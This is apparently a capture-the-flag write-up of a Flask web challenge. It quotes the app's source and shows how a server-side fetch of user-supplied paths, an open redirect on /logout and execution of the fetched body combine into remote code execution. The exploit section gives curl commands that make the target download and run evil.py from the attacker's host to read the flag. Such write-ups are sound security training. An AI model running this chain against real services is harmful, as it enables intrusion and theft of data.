![cover](images/cloudy/cover.jpg)

## Overview

Cloudy is a web challenge, a Flask dashboard behind nginx with two containers: the app itself (uwsgi as root, SAFE_USER=troll) and an internal nginx the app fetches through. The source zip ships with the challenge, and reading app.py and the docker-compose first tells you the exact internal URL shape and the execution principal. The flag lives at /flag.txt (774, readable by troll).

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.100.6
PORT      STATE SERVICE
27025/tcp open  unknown
$ curl -sk http://10.10.100.6:27025/ | grep -o "<title>[^<]*"
$ # Flask dashboard, register and login with any credentials
```

## Enumeration: the source

The challenge ships a source zip. The core feature, /run, is a download-and-run endpoint. The full handler from app.py:

```bash
@app.route('/run', methods=['POST'])
def run():
    username = session.get('username')
    if username:
        if not request.form.get('file'):
            return abort(404)
        file_url = request.form.get('file')
        file_url = f'{HOSTNAME}{file_url}'          # (1) prefix, not a join of a trusted base
        try:
            r = requests.get(file_url, allow_redirects=True)   # (2) server-side fetch, follows redirects
        except Exception as e:
            return abort(404)
        fp = tempfile.NamedTemporaryFile(delete=True)
        with open(fp.name, 'w') as f:
            f.write(r.text)                          # (3) fetched body written to disk
        os.chmod(fp.name, 0o777)
        fp.file.close()
        try:
            output = subprocess.check_output(
                ['runuser', '-l', SAFE_USER, '-c', f'python {fp.name}'])   # (4) EXECUTED
        except Exception as e:
            return abort(404)
        local_db[username]['history'].append(output)  # (5) output reflected on /history
        return render_template('history.html', history=local_db[username]['history'])
```

The redirect that closes the loop, /logout, has an unvalidated open redirect:

```bash
@app.route('/logout', methods=['GET'])
def logout():
    redirect_url = request.args.get('redirect', '/login')
    ...
    return redirect(redirect_url)
```

The chain: (1) the URL is HOSTNAME plus the attacker value, so the fetch always starts on the internal nginx but the path is ours; (2) redirects are followed blindly; (3) the response body is saved; (4) it is executed with python as troll; (5) the stdout is shown on /history.

## Exploit

Register, serve a payload, then point /run at the internal /logout with a redirect to my server:

```bash
$ curl -sk -c c.txt -X POST "http://10.10.100.6:27025/register" -d "username=u&password=p"
$ cat > evil.py << 'PYEOF'
print(open("/flag.txt").read())
PYEOF
$ # serve evil.py on 8892
$ curl -sk -b c.txt -X POST "http://10.10.100.6:27025/run" \
    -d "file=/logout?redirect=http://10.10.0.186:8892/evil.py"
$ curl -sk -b c.txt "http://10.10.100.6:27025/history"
nestcon{cloudy_bce237a6fe59}
```

![the download-and-run chain and the flag on history](images/cloudy/t2_flag.png)

Why it works: the file parameter is not restricted to the intended paths, so any path on the internal host works, including /logout. The redirect target is never re-validated, which turns the internal fetch into an arbitrary URL fetch that doubles as the code delivery channel. The fetched body is trusted as code and executed, the whole feature is a download-and-run endpoint with no sandboxing and no source restriction. The pattern to remember: a download-and-run endpoint plus any unvalidated redirect on the same host equals SSRF into a self-redirect into code execution with visible output.
